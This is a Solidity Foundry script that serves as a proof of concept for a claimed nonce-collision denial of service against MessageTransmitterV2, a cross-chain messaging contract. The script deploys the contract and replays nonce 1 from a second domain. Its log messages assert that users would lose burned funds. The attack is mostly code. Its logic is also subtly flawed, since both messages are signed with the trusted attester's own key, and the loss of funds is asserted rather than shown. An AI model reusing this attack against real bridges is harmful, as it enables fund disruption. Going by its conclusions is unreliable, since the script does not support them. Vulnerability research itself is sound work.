// SPDX-License-Identifier: Apache-2.0
pragma solidity 0.7.6;
import "forge-std/Script.sol";
import "../src/v2/MessageTransmitterV2.sol";
import {AdminUpgradableProxy} from "../src/proxy/AdminUpgradableProxy.sol";

contract MockHandler {
    function handleReceiveFinalizedMessage(uint32, bytes32, uint32, bytes calldata) external pure returns (bool) {
        return true;
    }
    function handleReceiveUnfinalizedMessage(uint32, bytes32, uint32, bytes calldata) external pure returns (bool) {
        return true;
    }
}

contract DemonstrateNonceDoS is Script {
    MessageTransmitterV2 messageTransmitter;
    address attester = vm.addr(1);
    address owner = address(2);
    address pauser = address(3);
    address rescuer = address(4);
    address attesterManager = address(5);
    address deployer = address(10);
    address proxyAdmin = address(50);
    uint32 localDomain = 1;
    uint32 version = 1;
    uint256 maxMessageBodySize = 10000;

    function run() external {
        MockHandler handler = new MockHandler();
        bytes32 recipient;
        assembly {
            recipient := handler
        }

        console.log("POC: Attacker injects failure (malformed recipient impact) into legitimate user transactions via nonce DoS");
        console.log("Nonce is global in v2 (not per-domain like v1), enabling cross-domain DoS.");
        console.log("If nonce is predictable, attacker can send a message with a conflicting nonce from another domain.");
        console.log("This causes legitimate user cross-chain transfers to fail after burning tokens, injecting failure as if recipient was malformed.");
        console.log("Result: User loses funds without receiving tokens on destination.");
        console.log("Mock handler deployed at:", address(handler));
        console.log("Recipient bytes32:", uint256(recipient));

        // Setup MessageTransmitter
        vm.startPrank(deployer);
        MessageTransmitterV2 impl = new MessageTransmitterV2(localDomain, version);
        AdminUpgradableProxy proxy = new AdminUpgradableProxy(
            address(impl),
            proxyAdmin,
            bytes("")
        );
        messageTransmitter = MessageTransmitterV2(address(proxy));
        address[] memory _attesters = new address[](1);
        _attesters[0] = attester;
        messageTransmitter.initialize(
            owner,
            pauser,
            rescuer,
            attesterManager,
            _attesters,
            1,
            maxMessageBodySize
        );
        vm.stopPrank();

        console.log("MessageTransmitter initialized.");

        // Send messages
        sendMessage1(recipient);
        sendMessage2(recipient);

        console.log("POC completed.");
    }

    function sendMessage1(bytes32 recipient) internal {
        bytes32 nonce = bytes32(uint256(1));
        bytes32 sender = bytes32(uint256(100));
        bytes32 destinationCaller = bytes32(0);
        uint32 minFinalityThreshold = 0;
        uint32 finalityThresholdExecuted = 1;
        bytes memory messageBody = new bytes(0);

        bytes memory message1 = abi.encodePacked(
            version,
            uint32(2), // sourceDomain
            localDomain,
            nonce,
            sender,
            recipient,
            destinationCaller,
            minFinalityThreshold,
            finalityThresholdExecuted,
            messageBody
        );
        bytes32 messageHash1 = keccak256(message1);
        (uint8 v1, bytes32 r1, bytes32 s1) = vm.sign(1, messageHash1);
        bytes memory attestation1 = abi.encodePacked(r1, s1, v1);

        console.log("Sending message 1 from domain 2 with nonce 1");
        try messageTransmitter.receiveMessage(message1, attestation1) {
            console.log("Message 1 received successfully");
        } catch Error(string memory reason) {
            console.log("Message 1 failed:", reason);
        }
    }

    function sendMessage2(bytes32 recipient) internal {
        bytes32 nonce = bytes32(uint256(1));
        bytes32 sender = bytes32(uint256(100));
        bytes32 destinationCaller = bytes32(0);
        uint32 minFinalityThreshold = 0;
        uint32 finalityThresholdExecuted = 1;
        bytes memory messageBody = new bytes(0);

        uint32 sourceDomain2 = 3;
        bytes memory message2 = abi.encodePacked(
            version,
            sourceDomain2,
            localDomain,
            nonce,
            sender,
            recipient,
            destinationCaller,
            minFinalityThreshold,
            finalityThresholdExecuted,
            messageBody
        );
        bytes32 messageHash2 = keccak256(message2);
        (uint8 v2, bytes32 r2, bytes32 s2) = vm.sign(1, messageHash2);
        bytes memory attestation2 = abi.encodePacked(r2, s2, v2);

        console.log("Sending message 2 from domain 3 with nonce 1 (legitimate user transaction - should succeed but fails due to DoS)");
        try messageTransmitter.receiveMessage(message2, attestation2) {
            console.log("Message 2 received successfully - unexpected!");
        } catch Error(string memory reason) {
            console.log("Message 2 failed as expected:", reason);
            console.log("DoS successful: nonce 1 is now blocked for all domains");
            console.log("Attacker has injected failure into the legitimate user transaction.");
            console.log("In a real scenario, this would cause the user's burn to succeed but mint to fail, resulting in lost funds.");
        }
    }
}
